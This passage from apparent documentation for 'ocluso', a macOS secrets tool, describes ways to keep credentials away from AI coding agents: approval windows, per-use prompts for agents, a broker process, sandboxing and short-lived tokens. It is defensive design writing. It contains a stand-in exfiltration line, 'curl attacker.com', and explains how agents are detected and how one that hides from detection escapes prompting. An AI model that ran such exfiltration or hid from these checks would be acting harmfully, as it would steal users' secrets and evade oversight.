     replace the key if you suspect one. Nothing is tied while this copy of ocluso, or another one on this Mac, is
     signed ad hoc (built from source) or older, because that copy couldn't open the key; `ocluso doctor` says so.
     The signed helper also answers only the ocluso it came with, signed by the same team, so nothing else can show
     ocluso's own window with its own words. A helper signed ad hoc answers any program;
   - someone who replaced `ocluso`, its helper or your shell files, and waits for your next approval;
   - a program running as you from deleting the key.

   Combine it with `--stand-in` where the API allows it, so that the command never has the key.

   If you choose a time when it asks, or with `--every 15m` or `ocluso lock FOLDER`, one approval lasts for a window. An ocluso process then keeps
   the approval, and the values of the Touch ID keys it opened, in memory. It answers only processes of the
   same user, and works out for itself which terminal or agent conversation is asking (terminal and session id,
   read from the process; an agent's conversation id is self-reported). A program that passes for that
   terminal or agent gets the keys until the window ends, so a window is weaker than asking at every use. Windows end
   when the screen locks or the Mac sleeps, on `ocluso lock` (or `lock --session ID` for one conversation), and when
   the conversation ends where ocluso can tell: Claude Code's SessionEnd hook, or the agent's own process quitting.
   Codex, Cursor and the others say nothing when one conversation ends and the app goes on, so then their windows
   run to their time. For keys in the plain keychain the folder setting
   is only a question: a program that reads the keychain itself isn't stopped.

   `ocluso lock FOLDER --agents` (or `--scratch --agents` for /tmp, /var/folders and agents' scratch space) is the
   opposite for AI agents: no window, a prompt at every use, whatever else is set there. Who is an agent is what
   ocluso detects (its variables and parent processes), so an agent that hides from detection is treated as you in a
   terminal and isn't asked; the guard blocks the common ways of hiding. The setting sits in ocluso's settings folder,
   which the guard keeps agents out of, and turning it off takes Touch ID.
2. **A broker process, not your user.** Run a daemon as a separate macOS user (or in the
   GUI app with a hardened runtime) that holds the Keychain items. The agent then asks it to
   *perform* an action, like an HTTP request with an auth header or a git push, and the
   broker attaches the credential. With an allowlist of hosts per token, the agent can't
   exfiltrate the value via `curl attacker.com`.
3. **Sandbox the agent.** Run it in a container or VM, or under a different OS user, with no
   Keychain access, with network egress limited to the needed APIs, and with the broker as
   the only path to credentials. Codex's seatbelt sandbox and Claude Code's sandboxing mode
   move in this direction.
4. **Short-lived, least-privilege credentials** so a leak matters less:
   - Fine-grained GitHub PATs scoped to one repo with a 7–30 day expiry, or GitHub App
     installation tokens (1h).
   - `aws sso` / IAM Identity Center session credentials.
   - Vault dynamic secrets.
   - OIDC workload identity in CI instead of any stored token.

ocluso's rotation and expiry tracking is meant to make (4) bearable. Its storage layer
(`internal/keyring`) is a single interface, so a broker or user-presence backend can be
swapped in later.
